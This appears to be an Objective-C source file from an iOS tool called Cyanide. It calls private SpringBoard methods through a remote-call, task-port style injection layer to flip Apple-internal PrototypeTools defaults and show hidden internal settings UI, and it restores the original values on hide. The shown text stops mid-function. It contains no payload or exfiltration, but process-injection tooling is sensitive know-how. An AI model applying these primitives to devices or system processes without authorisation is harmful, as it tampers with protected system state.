//
//  sb_internal_settings.m
//  Cyanide
//
//  See sb_internal_settings.h. Facts from the iOS 27.0.1 (24A446) binaries
//  extracted from the IPSW dyld cache:
//   - SpringBoard contains SBPrototypeController (+sharedInstance,
//     -rootSettings, PTUIClient) and SBRootSettings (PTSettings subclass).
//     The classic -showOrHide is gone; presentation normally goes through a
//     PrototypeToolsUI XPC server (PTUIServer showPrototypingUI etc.).
//   - PrototypeToolsUI.framework is LC_LOAD_DYLIB-linked into SpringBoard and
//     contains PTUISettingsController (-initWithRootSettings:,
//     -initWithRootModule:, _canShowWhileLocked) — the settings table UI.
//   - SpringBoard contains dozens of PTDomain subclasses (SBAppSwitcherDomain,
//     SBHomeGestureDomain, ...) each with +rootSettings / +rootSettingsClass.
//  So the UI can be built in-process: PTUISettingsController with the root
//  settings object, in our own overlay UIWindow at a high window level.
//  The window/controller are retained by a state dictionary associated with
//  UIApplication, so hide works from a later session. Dismissing via the
//  controller's own dismiss button leaves the (hidden) window in place;
//  hide removes it. A respring discards everything.
//

#import "sb_internal_settings.h"
#import "pt_domain_catalog.h"
#import "remote_objc.h"
#import "../LogTextView.h"
#import "../TaskRop/RemoteCall.h"

#import <stdio.h>
#import <string.h>
#import <stdlib.h>
#import <dlfcn.h>
#import <unistd.h>

static uint64_t sbis_assoc_get(uint64_t owner, const char *keyName)
{
    uint64_t key = r_sel(keyName);
    if (!r_is_objc_ptr(owner) || !key) return 0;
    uint64_t value = r_dlsym_call(R_TIMEOUT, "objc_getAssociatedObject",
                                  owner, key, 0, 0, 0, 0, 0, 0);
    return r_is_objc_ptr(value) ? value : 0;
}

static void sbis_assoc_set(uint64_t owner, const char *keyName, uint64_t value)
{
    uint64_t key = r_sel(keyName);
    if (!r_is_objc_ptr(owner) || !key) return;
    r_dlsym_call(R_TIMEOUT, "objc_setAssociatedObject",
                 owner, key, value, 1 /* RETAIN_NONATOMIC */, 0, 0, 0, 0);
}

static uint64_t sbis_app(void)
{
    uint64_t cls = r_class("UIApplication");
    if (!r_is_objc_ptr(cls)) return 0;
    uint64_t app = r_msg2_main(cls, "sharedApplication", 0, 0, 0, 0);
    return r_is_objc_ptr(app) ? app : 0;
}

// Diagnostics for the black-overlay investigation (2026-12-30 user
// measurement: navStack=1, topViewSubviews=5, yet no rows drawn).
// One measurement must separate: empty module vs table not connected
// vs view not laid out / not visible.
static void sbis_class_name(uint64_t obj, char *out, size_t outLen)
{
    if (outLen) out[0] = 0;
    if (!r_is_objc_ptr(obj)) return;
    uint64_t cls = r_msg2_main(obj, "class", 0, 0, 0, 0);
    if (!r_is_objc_ptr(cls)) return;
    uint64_t name = r_dlsym_call(R_TIMEOUT, "NSStringFromClass",
                                 cls, 0, 0, 0, 0, 0, 0, 0);
    if (r_is_objc_ptr(name)) r_read_nsstring(name, out, outLen);
}

static uint64_t sbis_count_of(uint64_t obj, const char *selName)
{
    if (!r_is_objc_ptr(obj) || !r_responds(obj, selName)) return 0;
    uint64_t value = r_msg2_main(obj, selName, 0, 0, 0, 0);
    if (!r_is_objc_ptr(value)) return value; // NSNumber-less count
    if (r_responds(value, "count"))
        return r_msg2_main(value, "count", 0, 0, 0, 0);
    return 0;
}

static uint64_t sbis_dict_get(uint64_t dict, const char *keyName)
{
    if (!r_is_objc_ptr(dict)) return 0;
    uint64_t key = r_nsstr_retained(keyName);
    if (!r_is_objc_ptr(key)) return 0;
    uint64_t value = r_msg2_main(dict, "objectForKey:", key, 0, 0, 0);
    r_msg2(key, "release", 0, 0, 0, 0);
    return r_is_objc_ptr(value) ? value : 0;
}

static void sbis_dict_set(uint64_t dict, const char *keyName, uint64_t value)
{
    if (!r_is_objc_ptr(dict)) return;
    uint64_t key = r_nsstr_retained(keyName);
    if (!r_is_objc_ptr(key)) return;
    if (r_is_objc_ptr(value)) {
        r_msg2_main(dict, "setObject:forKey:", value, key, 0, 0);
    } else {
        r_msg2_main(dict, "removeObjectForKey:", key, 0, 0, 0);
    }
    r_msg2(key, "release", 0, 0, 0, 0);
}

static uint64_t sbis_noarg_invocation(uint64_t target, const char *selName)
{
    if (!r_is_objc_ptr(target) || !selName || !r_responds(target, selName)) return 0;
    uint64_t sel = r_sel(selName);
    if (!sel) return 0;
    uint64_t signature = r_msg2_main(target, "methodSignatureForSelector:", sel, 0, 0, 0);
    if (!r_is_objc_ptr(signature)) return 0;
    uint64_t invCls = r_class("NSInvocation");
    uint64_t invocation = r_is_objc_ptr(invCls)
        ? r_msg2_main(invCls, "invocationWithMethodSignature:", signature, 0, 0, 0) : 0;
    if (!r_is_objc_ptr(invocation)) return 0;
    uint64_t retained = r_msg2_main(invocation, "retain", 0, 0, 0, 0);
    if (r_is_objc_ptr(retained)) invocation = retained;
    r_msg2_main(invocation, "setTarget:", target, 0, 0, 0);
    r_msg2_main(invocation, "setSelector:", sel, 0, 0, 0);
    r_msg2_main(invocation, "retainArguments", 0, 0, 0, 0);
    return invocation;
}

// Proper route only, mirroring the system's own sequence in the
// 27.0.1 SpringBoard binary (disassembly of SBPrototypeController):
//   - Key events (volume+ =1, volume- =2, ringer switch =3, ringer
//     button =4) go _handlePrototypingEvent: -> _shouldSendEvent:
//     (gate: SBPlatformController.isInternalInstall, then a second
//     per-event check) -> _sendEvent: -> proxy handlePrototypingEvent:.
//   - _updateRemoteEditingState (same internal gate, then a second
//     boolean) does: _createConnection if needed, proxy
//     launchForRemoteEditing, then _acquireRemotePrototypingAssertion.
//   - _createConnection builds NSXPCConnection to the mach service
//     com.apple.internal.prototyped (options 0x1000 privileged), sets
//     _PTUIServerInterface as remote interface, _PTUIClientInterface
//     as exported interface with the controller as exported object,
//     and resumes.
//   - The UI itself is the prototyped daemon's scene, hosted by
//     SpringBoard through SBPrototypeToolsSceneController (workspace
//     com.apple.SpringBoard.SceneWorkspace.PrototypeTools, jobLabel
//     com.apple.internal.prototyped, traits role PrototypeTools,
//     hostLevel = base + 265, _canShowWhileLocked, requiresKeyboard):
//     a system overlay above the home screen, lock screen and apps,
//     not a window inside Cyanide and not a home-screen icon.
// The XPC proxy accepts messages even when the daemon does not exist
// (customer builds have no prototyped job), and the messages are
// fire-and-forget, so "sent" proves nothing. Success is therefore
// judged by the connection's processIdentifier becoming non-zero
// after the show request; otherwise this fails loudly with the gate
// values in the log. No substitute UI is shown.
static int sbis_connection_pid(uint64_t connection)
{
    if (!r_is_objc_ptr(connection) ||
        !r_responds(connection, "processIdentifier")) return -1;
    uint64_t pid = r_msg2_main(connection, "processIdentifier", 0, 0, 0, 0);
    return (int)(int64_t)pid;
}

// PTDefaults keys this file writes on Show (all getter+setter pairs
// DSC-present in 24A446; remotePrototypingEnabled has a getter only,
// so it stays probe-only). Originals are captured once, before the
// first write, into a dictionary associated with UIApplication in
// SpringBoard, so Hide from a later session can restore them. Hide
// restores and clears that cache; a respring discards it with the
// rest of SpringBoard state (the PTDefaults values themselves are
// defaults-backed, so without Hide they stay as Show left them).
static const struct { const char *getter; const char *setter; }
kSBISPTDefaultsKeys[] = {
    { "prototypeSettingsEnabled", "setPrototypeSettingsEnabled:" },
    { "activePrototypingEnabled", "setActivePrototypingEnabled:" },
    { "volumeUpShowsUI", "setVolumeUpShowsUI:" },
    { "volumeDownShowsUI", "setVolumeDownShowsUI:" },
    { "ringerSwitchShowsUI", "setRingerSwitchShowsUI:" },
    { "ringerButtonShowsUI", "setRingerButtonShowsUI:" },
};

static uint64_t sbis_pt_defaults(void)
{
    uint64_t cls = r_class("PTDefaults");
    uint64_t defaults = r_is_objc_ptr(cls)
        ? r_msg2_main(cls, "sharedInstance", 0, 0, 0, 0) : 0;
    return r_is_objc_ptr(defaults) ? defaults : 0;
}

static void sbis_pt_capture_originals(uint64_t defaults)
{
    uint64_t app = sbis_app();
    if (!app || !r_is_objc_ptr(defaults)) return;
    if (sbis_assoc_get(app, "cyanideSBInternalPTDefaultsOriginals")) return;
    uint64_t dictCls = r_class("NSMutableDictionary");
    uint64_t dict = r_is_objc_ptr(dictCls)
        ? r_msg2_main(dictCls, "alloc", 0, 0, 0, 0) : 0;
    dict = r_is_objc_ptr(dict) ? r_msg2_main(dict, "init", 0, 0, 0, 0) : 0;
    if (!r_is_objc_ptr(dict)) return;
    uint64_t numCls = r_class("NSNumber");
    for (unsigned i = 0;
         i < sizeof(kSBISPTDefaultsKeys) / sizeof(kSBISPTDefaultsKeys[0]);
         i++) {
        const char *getter = kSBISPTDefaultsKeys[i].getter;
        if (!r_responds(defaults, getter) || !r_is_objc_ptr(numCls)) {
            printf("[SBINTERNAL] diag: PTDefaults %s original unknown "
                   "(getter missing); Hide cannot restore it\n", getter);
            continue;
        }
        int value = (r_msg2_main(defaults, getter, 0, 0, 0, 0) & 0xff) ? 1 : 0;
        uint64_t boxed = r_msg2_main(numCls, "numberWithBool:", value, 0, 0, 0);
        if (r_is_objc_ptr(boxed)) sbis_dict_set(dict, getter, boxed);
    }
    sbis_assoc_set(app, "cyanideSBInternalPTDefaultsOriginals", dict);
    r_msg2_main(dict, "release", 0, 0, 0, 0);
    printf("[SBINTERNAL] diag: PTDefaults originals captured\n");
}

static void sbis_pt_restore_originals(void)
{
    uint64_t app = sbis_app();
    uint64_t dict = app
        ? sbis_assoc_get(app, "cyanideSBInternalPTDefaultsOriginals") : 0;
    if (!r_is_objc_ptr(dict)) {
        printf("[SBINTERNAL] hide: no captured PTDefaults originals "
               "(Show did not write them in this SpringBoard)\n");
        return;
    }
    uint64_t defaults = sbis_pt_defaults();
    if (r_is_objc_ptr(defaults)) {
        for (unsigned i = 0;
             i < sizeof(kSBISPTDefaultsKeys) / sizeof(kSBISPTDefaultsKeys[0]);
             i++) {
            const char *getter = kSBISPTDefaultsKeys[i].getter;
            const char *setter = kSBISPTDefaultsKeys[i].setter;
            uint64_t boxed = sbis_dict_get(dict, getter);
            if (!r_is_objc_ptr(boxed) || !r_responds(defaults, setter))
                continue;
            int value = (r_msg2_main(boxed, "boolValue", 0, 0, 0, 0) & 0xff)
                ? 1 : 0;
            r_msg2_main(defaults, setter, value, 0, 0, 0);
            int readback = r_responds(defaults, getter)
                ? ((r_msg2_main(defaults, getter, 0, 0, 0, 0) & 0xff) ? 1 : 0)
                : -1;
            printf("[SBINTERNAL] hide: PTDefaults %s restored to %d "
                   "(readback %d)\n", getter, value, readback);
        }
    }
    // Cache cleared only after the restore attempt, so a later Show
    // captures fresh originals instead of reusing stale ones.
    sbis_assoc_set(app, "cyanideSBInternalPTDefaultsOriginals", 0);
}

static void sbis_log_gates(uint64_t controller)
{
    uint64_t platformCls = r_class("SBPlatformController");
    uint64_t platform = r_is_objc_ptr(platformCls)
        ? r_msg2_main(platformCls, "sharedInstance", 0, 0, 0, 0) : 0;
    int internal = -1;
    if (r_is_objc_ptr(platform) && r_responds(platform, "isInternalInstall"))
        internal = (r_msg2_main(platform, "isInternalInstall", 0, 0, 0, 0) & 0xff) ? 1 : 0;
    printf("[SBINTERNAL] diag: gate isInternalInstall=%d\n", internal);
    // PTDefaults (PrototypeTools) is the second gate: _eventShowsUI:
    // requires prototypeSettingsEnabled plus the per-event ShowsUI
    // flag (VolumeUpShowsUI etc., defaults keys PrototypeSettings-
    // Enabled/ActivePrototypingEnabled/RemotePrototypingEnabled).
    // No Control Center button or status-bar gesture entry exists in
    // the 27.0.1 SpringBoard binary; the entry is the hardware key
    // event, and showOrHide is gone.
    uint64_t defaultsCls = r_class("PTDefaults");
    uint64_t defaults = r_is_objc_ptr(defaultsCls)
        ? r_msg2_main(defaultsCls, "sharedInstance", 0, 0, 0, 0) : 0;
    if (r_is_objc_ptr(defaults)) {
        const char *keys[] = { "prototypeSettingsEnabled",
                               "activePrototypingEnabled",
                               "remotePrototypingEnabled",
                               "volumeUpShowsUI", "volumeDownShowsUI",
                               "ringerSwitchShowsUI", "ringerButtonShowsUI" };
        for (unsigned i = 0; i < sizeof(keys) / sizeof(keys[0]); i++) {
            int value = -1;
            if (r_responds(defaults, keys[i]))
                value = (r_msg2_main(defaults, keys[i], 0, 0, 0, 0) & 0xff) ? 1 : 0;
            printf("[SBINTERNAL] diag: PTDefaults %s=%d\n", keys[i], value);
        }
        // Enabling the feature is part of the proper route: set the
        // same defaults the internal settings UI would set. Capture
        // the originals first (once per SpringBoard) so Hide can
        // restore them; setRemotePrototypingEnabled: is absent in
        // the 24A446 DSC and stays unwritten.
        sbis_pt_capture_originals(defaults);
        for (unsigned i = 0;
             i < sizeof(kSBISPTDefaultsKeys) / sizeof(kSBISPTDefaultsKeys[0]);
             i++) {
            const char *setter = kSBISPTDefaultsKeys[i].setter;
            if (r_responds(defaults, setter))
                r_msg2_main(defaults, setter, 1, 0, 0, 0);
            const char *getter = kSBISPTDefaultsKeys[i].getter;
            int readback = r_responds(defaults, getter)
                ? ((r_msg2_main(defaults, getter, 0, 0, 0, 0) & 0xff) ? 1 : 0)
                : -1;
            printf("[SBINTERNAL] diag: PTDefaults %s after set=%d\n",
                   getter, readback);
        }
    }
    if (r_is_objc_ptr(controller) && r_responds(controller, "_shouldSendEvent:")) {
        for (uint64_t event = 1; event <= 4; event++) {
            uint64_t should = r_msg2_main(controller, "_shouldSendEvent:",
                                          event, 0, 0, 0);
            printf("[SBINTERNAL] diag: gate _shouldSendEvent:%llu=%d\n",
                   (unsigned long long)event, (should & 0xff) ? 1 : 0);
        }
    }
}

static bool sbis_try_proper_route(uint64_t controller)
{
    if (!r_is_objc_ptr(controller)) return false;
    sbis_log_gates(controller);

    // Reuse a live connection; _createConnection unconditionally
    // replaces the ivar, which would drop a working session.
    uint64_t connection = r_ivar_value(controller,
                                       "_prototypingUIServerConnection");
    if (!r_is_objc_ptr(connection) &&
        r_responds(controller, "_createConnection")) {
        r_msg2_main(controller, "_createConnection", 0, 0, 0, 0);
        connection = r_ivar_value(controller,
                                  "_prototypingUIServerConnection");
    }
    printf("[SBINTERNAL] diag: proper route connection=0x%llx pid=%d\n",
           (unsigned long long)connection, sbis_connection_pid(connection));
    if (!r_is_objc_ptr(connection)) return false;
    if (!r_responds(connection, "remoteObjectProxy")) return false;
    uint64_t proxy = r_msg2_main(connection, "remoteObjectProxy", 0, 0, 0, 0);
    printf("[SBINTERNAL] diag: proper route proxy=0x%llx\n",
           (unsigned long long)proxy);
    if (!r_is_objc_ptr(proxy)) return false;

    // System sequence: launch the daemon for remote editing, keep it
    // alive with the background assertion, add its window, then show.
    if (r_responds(proxy, "launchForRemoteEditing")) {
        r_msg2_main(proxy, "launchForRemoteEditing", 0, 0, 0, 0);
        printf("[SBINTERNAL] diag: launchForRemoteEditing sent\n");
    }
    if (r_responds(controller, "_acquireRemotePrototypingAssertion")) {
        r_msg2_main(controller, "_acquireRemotePrototypingAssertion",
                    0, 0, 0, 0);
        printf("[SBINTERNAL] diag: remote prototyping assertion acquired\n");
    }
    if (r_responds(proxy, "addPrototypingWindow")) {
        r_msg2_main(proxy, "addPrototypingWindow", 0, 0, 0, 0);
        printf("[SBINTERNAL] diag: addPrototypingWindow sent\n");
    }
    if (!r_responds(proxy, "showPrototypingUI")) return false;
    r_msg2_main(proxy, "showPrototypingUI", 0, 0, 0, 0);
    printf("[SBINTERNAL] diag: showPrototypingUI sent, waiting for daemon\n");

    // The daemon is launched on demand by the mach service lookup;
    // give it a bounded window to appear, then judge by pid.
    for (int i = 0; i < 20; i++) {
        int pid = sbis_connection_pid(connection);
        if (pid > 0) {
            log_user("[SBINTERNAL] Prototyping UI daemon connected "
                     "(pid=%d); UI is the system overlay scene "
                     "(PrototypeTools workspace).\n", pid);
            return true;
        }
        usleep(250000);
    }
    log_user("[SBINTERNAL] Prototyping UI daemon did not connect "
             "(pid=%d): the com.apple.internal.prototyped service is "
             "not running in this environment.\n", sbis_connection_pid(connection));
    return false;
}

bool sb_internal_settings_hide_in_session(void)
{
    // Proper route: hidePrototypingUI through the same proxy.
    {
        uint64_t controllerCls = r_class("SBPrototypeController");
        uint64_t controller = r_is_objc_ptr(controllerCls)
            ? r_msg2_main(controllerCls, "sharedInstance", 0, 0, 0, 0) : 0;
        uint64_t connection = r_is_objc_ptr(controller)
            ? r_ivar_value(controller, "_prototypingUIServerConnection") : 0;
        uint64_t proxy = r_is_objc_ptr(connection) &&
                         r_responds(connection, "remoteObjectProxy")
            ? r_msg2_main(connection, "remoteObjectProxy", 0, 0, 0, 0) : 0;
        if (r_is_objc_ptr(proxy) && r_responds(proxy, "hidePrototypingUI")) {
            r_msg2_main(proxy, "hidePrototypingUI", 0, 0, 0, 0);
            printf("[SBINTERNAL] hidePrototypingUI sent via PTUIServer proxy\n");
        }
        if (r_is_objc_ptr(controller) &&
            r_responds(controller, "_invalidateRemotePrototypingAssertion"))
            r_msg2_main(controller, "_invalidateRemotePrototypingAssertion",
                        0, 0, 0, 0);
    }
    // Restore the PTDefaults values Show overwrote (prototype/active
    // enables + the four volume/ringer ShowsUI flags) and clear the
    // captured-originals cache, whether or not the substitute window
    // state exists: the proper route writes them too.
    sbis_pt_restore_originals();
    uint64_t app = sbis_app();
    if (!app) return false;
    uint64_t state = sbis_assoc_get(app, "cyanideSBInternalSettingsState");
    if (!state) {
        printf("[SBINTERNAL] hide: no state (not shown)\n");
        return true;
    }
    uint64_t window = sbis_dict_get(state, "window");
    if (r_is_objc_ptr(window)) {
        r_msg2_main(window, "setHidden:", 1, 0, 0, 0);
        r_msg2_main(window, "setRootViewController:", 0, 0, 0, 0);
    }
    sbis_assoc_set(app, "cyanideSBInternalSettingsState", 0);
    log_user("[SBINTERNAL] Internal settings hidden.\n");
    return true;
}

void sb_internal_settings_forget_remote_state(void)
{
    // Deliberately nothing to drop app-side: the window state and the
    // captured PTDefaults originals live in SpringBoard (associated
    // with UIApplication), so they survive a session reconnect and
    // Hide can still restore them. Clearing them here would orphan
    // the PTDefaults writes Show made. A respring discards both.
    printf("[SBINTERNAL] forget: no app-side state; SpringBoard state "
           "kept for Hide/restore\n");
}

// PTDomain curation Phase A (read-only): resolve each curated
// property's live settings object and read it back. No setter is
// ever sent from here; see pt_domain_catalog.h for the 29-property
// set and what was deliberately excluded.
static uint64_t sbis_pt_curated_root(const char *domainClassName)
{
    if (domainClassName && domainClassName[0]) {
        uint64_t domainCls = r_class(domainClassName);
        if (!r_is_objc_ptr(domainCls) ||
            !r_responds(domainCls, "rootSettings")) return 0;
        uint64_t root = r_msg2_main(domainCls, "rootSettings", 0, 0, 0, 0);
        return r_is_objc_ptr(root) ? root : 0;
    }
    uint64_t controllerCls = r_class("SBPrototypeController");
    uint64_t controller = r_is_objc_ptr(controllerCls) &&
                          r_responds(controllerCls, "sharedInstance")
        ? r_msg2_main(controllerCls, "sharedInstance", 0, 0, 0, 0) : 0;
    if (!r_is_objc_ptr(controller) ||
        !r_responds(controller, "rootSettings")) return 0;
    uint64_t root = r_msg2_main(controller, "rootSettings", 0, 0, 0, 0);
    return r_is_objc_ptr(root) ? root : 0;
}

bool sb_internal_pt_curated_probe_in_session(void)
{
    size_t total = pt_curated_property_count();
    size_t read = 0, missing = 0;
    printf("[PTCUR] probe start: %zu curated properties (read-only)\n",
           total);
    for (size_t i = 0; i < total; i++) {
        const PTCuratedProperty *entry = pt_curated_property_at(i);
        const char *domain = entry->domainClassName[0]
            ? entry->domainClassName : "SBRootSettings";
        uint64_t root = sbis_pt_curated_root(entry->domainClassName);
        char rootClass[128] = "";
        sbis_class_name(root, rootClass, sizeof(rootClass));
        uint64_t target = root;
        if (target && entry->child) {
            target = r_responds(target, entry->child)
                ? r_msg2_main(target, entry->child, 0, 0, 0, 0) : 0;
            if (!r_is_objc_ptr(target)) target = 0;
        }
        char targetClass[128] = "";
        sbis_class_name(target, targetClass, sizeof(targetClass));
        if (!target || !r_responds(target, entry->property)) {
            missing++;
            printf("[PTCUR] %s.%s%s%s=missing rootClass=%s "
                   "targetClass=%s\n",
                   domain, entry->child ? entry->child : "",
                   entry->child ? "." : "", entry->property,
                   rootClass[0] ? rootClass : "(none)",
                   targetClass[0] ? targetClass : "(none)");
            continue;
        }
        if (entry->type == 'd') {
            double value = 0;
            if (!r_msg2_main_struct_ret(target, entry->property,
                                        &value, sizeof(value),
                                        NULL, 0, NULL, 0, NULL, 0,
                                        NULL, 0)) {
                missing++;
                printf("[PTCUR] %s.%s%s%s=missing (double read failed) "
                       "rootClass=%s targetClass=%s\n",
                       domain, entry->child ? entry->child : "",
                       entry->child ? "." : "", entry->property,
                       rootClass, targetClass);
                continue;
            }
            read++;
            printf("[PTCUR] %s.%s%s%s=%g rootClass=%s targetClass=%s\n",
                   domain, entry->child ? entry->child : "",
                   entry->child ? "." : "", entry->property, value,
                   rootClass, targetClass);
        } else {
            uint64_t value = r_msg2_main(target, entry->property,
                                         0, 0, 0, 0);
            read++;
            printf("[PTCUR] %s.%s%s%s=%d rootClass=%s targetClass=%s\n",
                   domain, entry->child ? entry->child : "",
                   entry->child ? "." : "", entry->property,
                   (value & 0xff) ? 1 : 0, rootClass, targetClass);
        }
    }
    printf("[PTCUR] probe done: read=%zu missing=%zu total=%zu\n",
           read, missing, total);
    log_user("[PTCUR] Curated PTDomain probe: read %zu of %zu "
             "properties (read-only; see log for values).\n",
             read, total);
    return read > 0;
}

// Build a PTModule from a PTSettings object's own key structure.
// This is the foundation the daemon normally provides through
// PTDomainServer/PTUIEditingServer proxy definitions; in-process we
// enumerate the settings keys directly (PTSettings -_allKeys /
// -_allChildAndLeafKeys, 24A446 PrototypeTools) and make one row per
// key: drill-down rows for child settings, value rows for leaves.
// Returns 0 when no keys/rows could be built; diag lines show the
// counts so one measurement separates empty settings from a broken
// table.
static uint64_t sbis_build_module(uint64_t settings)
{
    uint64_t keys = 0;
    const char *keySels[] = {"_allChildAndLeafKeys", "_allKeys", NULL};
    for (int i = 0; keySels[i] && !r_is_objc_ptr(keys); i++) {
        if (r_responds(settings, keySels[i]))
            keys = r_msg2_main(settings, keySels[i], 0, 0, 0, 0);
    }
    uint64_t keyCount = sbis_count_of(keys, "count");
    // NSSet has no objectAtIndex:; normalize to an array.
    uint64_t keyArray = keys;
    if (r_is_objc_ptr(keys) && !r_responds(keys, "objectAtIndex:") &&
        r_responds(keys, "allObjects"))
        keyArray = r_msg2_main(keys, "allObjects", 0, 0, 0, 0);
    printf("[SBINTERNAL] diag: build module keys=%llu\n",
           (unsigned long long)keyCount);
    if (!r_is_objc_ptr(keyArray) || keyCount == 0) return 0;

    uint64_t arrayCls = r_class("NSMutableArray");
    uint64_t rows = r_is_objc_ptr(arrayCls)
        ? r_msg2_main(arrayCls, "array", 0, 0, 0, 0) : 0;
    if (!r_is_objc_ptr(rows)) return 0;
    uint64_t rowCls = r_class("PTRow");
    uint64_t drillCls = r_class("PTDrillDownRow");
    uint64_t settingsCls = r_class("PTSettings");
    uint64_t builtRows = 0;
    for (uint64_t i = 0; i < keyCount && i < 512; i++) {
        uint64_t key = r_msg2_main(keyArray, "objectAtIndex:", i, 0, 0, 0);
        if (!r_is_objc_ptr(key)) continue;
        // Child settings object => drill-down row; otherwise value row.
        uint64_t child = r_responds(settings, "valueForKey:")
            ? r_msg2_main(settings, "valueForKey:", key, 0, 0, 0) : 0;
        bool isChild = r_is_objc_ptr(child) && r_is_objc_ptr(settingsCls) &&
                       r_responds(child, "isKindOfClass:") &&
                       r_msg2_main(child, "isKindOfClass:",
                                   settingsCls, 0, 0, 0);
        uint64_t row = 0;
        if (isChild && r_is_objc_ptr(drillCls) &&
            r_responds(drillCls, "rowWithTitle:childSettingsKeyPath:"))
            row = r_msg2_main(drillCls,
                              "rowWithTitle:childSettingsKeyPath:",
                              key, key, 0, 0);
        else if (r_is_objc_ptr(rowCls) &&
                 r_responds(rowCls, "rowWithTitle:valueKeyPath:"))
            row = r_msg2_main(rowCls, "rowWithTitle:valueKeyPath:",
                              key, key, 0, 0);
        if (r_is_objc_ptr(row)) {
            r_msg2_main(rows, "addObject:", row, 0, 0, 0);
            builtRows++;
        }
    }
    printf("[SBINTERNAL] diag: build module rows=%llu\n",
           (unsigned long long)builtRows);
    if (builtRows == 0) return 0;

    uint64_t moduleCls = r_class("PTModule");
    if (!r_is_objc_ptr(moduleCls)) return 0;
    uint64_t title = r_nsstr_retained("Prototyping");
    uint64_t section = r_responds(moduleCls, "sectionWithRows:title:")
        ? r_msg2_main(moduleCls, "sectionWithRows:title:",
                      rows, title, 0, 0) : 0;
    uint64_t contents = r_is_objc_ptr(arrayCls)
        ? r_msg2_main(arrayCls, "array", 0, 0, 0, 0) : 0;
    if (r_is_objc_ptr(contents) && r_is_objc_ptr(section))
        r_msg2_main(contents, "addObject:", section, 0, 0, 0);
    uint64_t module = r_is_objc_ptr(contents) &&
                      r_responds(moduleCls, "moduleWithTitle:contents:")
        ? r_msg2_main(moduleCls, "moduleWithTitle:contents:",
                      title, contents, 0, 0) : 0;
    if (r_is_objc_ptr(title)) r_msg2(title, "release", 0, 0, 0, 0);
    if (!r_is_objc_ptr(module)) return 0;
    if (r_responds(module, "setSettings:"))
        r_msg2_main(module, "setSettings:", settings, 0, 0, 0);
    if (r_responds(module, "setTitle:"))
        r_msg2_main(module, "setTitle:",
                    r_nsstr_retained("Prototyping"),
                    0, 0, 0);
    printf("[SBINTERNAL] diag: built module sections=%llu "
           "enabledSections=%llu\n",
           (unsigned long long)sbis_count_of(module, "numberOfSections"),
           (unsigned long long)sbis_count_of(module, "enabledSections"));
    return module;
}


// Daemon-equivalent foundation, matched step by step against the
// prototyped binary (24A446, class-dump + strings):
//   daemon: Servers.domainServer = PTDomainServer; editingServer is
//     lazy PTUIEditingServer(dataSource: domainServer,
//     delegate: domainServer); domains register over XPC
//     (registerDomainWithInfo: + proxy definition);
//     PTDRootModuleController(domainServer, editingServer).module
//     wraps editingServer.settingsEditingModule with volume /
//     hardware-event / kill sections (daemon-only class, absent
//     from PrototypeToolsUI/SpringBoard);
//     SceneDelegate: PTUISettingsController(initWithRootModule:)
//     in prototyped.Window(initWithWindowScene:).
//   substitute: same PTDomainServer + PTUIEditingServer pair built
//     in-process in SpringBoard (both frameworks are linked there),
//     SB PTDomains registered directly from their _domainInfo, and
//     settingsEditingModule presented the same way. Differences that
//     remain, by construction: no XPC/proxy/archive persistence
//     (edits write the live settings objects), no daemon-only
//     volume/hardware/kill sections, and our overlay window instead
//     of the daemon scene. The key-enumeration module below is NOT
//     equivalent (flat key rows, no domain grouping, no typed rows
//     from settingsControllerModule) and is only a last fallback,
//     announced in the log.
// Domain class names live in pt_domain_catalog.m (single source
// shared with the Settings picker); registration iterates it below.

// Returns the settingsEditingModule, or 0. domainServer/editingServer
// are returned through the out params so the caller can retain them
// for the UI's lifetime (the daemon keeps them in Servers).
static uint64_t sbis_build_daemon_module(const char *domainClassName,
                                         uint64_t *outDomainServer,
                                         uint64_t *outEditingServer)
{
    if (outDomainServer) *outDomainServer = 0;
    if (outEditingServer) *outEditingServer = 0;
    uint64_t serverCls = r_class("PTDomainServer");
    uint64_t editingCls = r_class("PTUIEditingServer");
    printf("[SBINTERNAL] diag: foundation PTDomainServerClass=0x%llx "
           "PTUIEditingServerClass=0x%llx\n",
           (unsigned long long)serverCls, (unsigned long long)editingCls);
    if (!r_is_objc_ptr(serverCls) || !r_is_objc_ptr(editingCls)) return 0;
    uint64_t domainServer = r_msg2_main(serverCls, "alloc", 0, 0, 0, 0);
    domainServer = r_is_objc_ptr(domainServer)
        ? r_msg2_main(domainServer, "init", 0, 0, 0, 0) : 0;
    if (!r_is_objc_ptr(domainServer)) return 0;

    // Register domains the way the XPC clients do, but in-process:
    // PTDomain _sharedInstance -> _domainInfo -> registerDomainWithInfo:.
    uint64_t attempted = 0, registered = 0;
    bool singleDomain = domainClassName && domainClassName[0];
    uint64_t nameCount = singleDomain ? 1 : pt_domain_catalog_count();
    for (uint64_t i = 0; i < nameCount; i++) {
        const char *name = singleDomain ? domainClassName
                                        : pt_domain_catalog_at(i)->className;
        uint64_t cls = r_class(name);
        if (!r_is_objc_ptr(cls)) continue;
        attempted++;
        uint64_t domain = r_responds(cls, "_sharedInstance")
            ? r_msg2_main(cls, "_sharedInstance", 0, 0, 0, 0) : 0;
        uint64_t info = r_is_objc_ptr(domain) &&
                        r_responds(domain, "_domainInfo")
            ? r_msg2_main(domain, "_domainInfo", 0, 0, 0, 0) : 0;
        if (!r_is_objc_ptr(info) && r_is_objc_ptr(domain)) {
            uint64_t infoCls = r_class("PTDomainInfo");
            uint64_t alloc = r_is_objc_ptr(infoCls)
                ? r_msg2_main(infoCls, "alloc", 0, 0, 0, 0) : 0;
            info = r_is_objc_ptr(alloc) &&
                   r_responds(alloc, "initWithDomain:")
                ? r_msg2_main(alloc, "initWithDomain:", domain, 0, 0, 0)
                : 0;
        }
        if (r_is_objc_ptr(info) &&
            r_responds(domainServer, "registerDomainWithInfo:")) {
            r_msg2_main(domainServer, "registerDomainWithInfo:",
                        info, 0, 0, 0);
            registered++;
        }
    }
    uint64_t domainInfoByID = r_responds(domainServer, "domainInfoByID")
        ? r_msg2_main(domainServer, "domainInfoByID", 0, 0, 0, 0) : 0;
    printf("[SBINTERNAL] diag: foundation domains attempted=%llu "
           "registered=%llu domainInfoByID=%llu\n",
           (unsigned long long)attempted, (unsigned long long)registered,
           (unsigned long long)sbis_count_of(domainInfoByID, "count"));

    uint64_t editingServer = r_msg2_main(editingCls, "alloc", 0, 0, 0, 0);
    editingServer = r_is_objc_ptr(editingServer) &&
                    r_responds(editingServer,
                               "initWithDataSource:delegate:forRemoteEditing:")
        ? r_msg2_main(editingServer,
                      "initWithDataSource:delegate:forRemoteEditing:",
                      domainServer, domainServer, 0, 0)
        : 0;
    if (!r_is_objc_ptr(editingServer)) {
        printf("[SBINTERNAL] diag: foundation PTUIEditingServer init failed\n");
        return 0;
    }
    if (r_responds(editingServer, "reloadDomains"))
